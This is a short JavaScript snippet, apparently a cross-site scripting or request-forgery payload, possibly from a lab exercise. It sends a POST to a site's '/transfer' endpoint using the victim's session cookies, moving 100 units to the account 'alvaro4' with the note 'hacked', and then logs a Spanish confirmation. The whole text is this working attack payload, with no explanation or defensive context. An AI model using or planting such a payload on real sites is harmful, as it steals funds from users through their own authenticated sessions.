fetch('/transfer', {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: 'to_username=alvaro4&amount=100&note=hacked',
  credentials: 'include'
}).then(() => console.log('Transferencia enviada'));
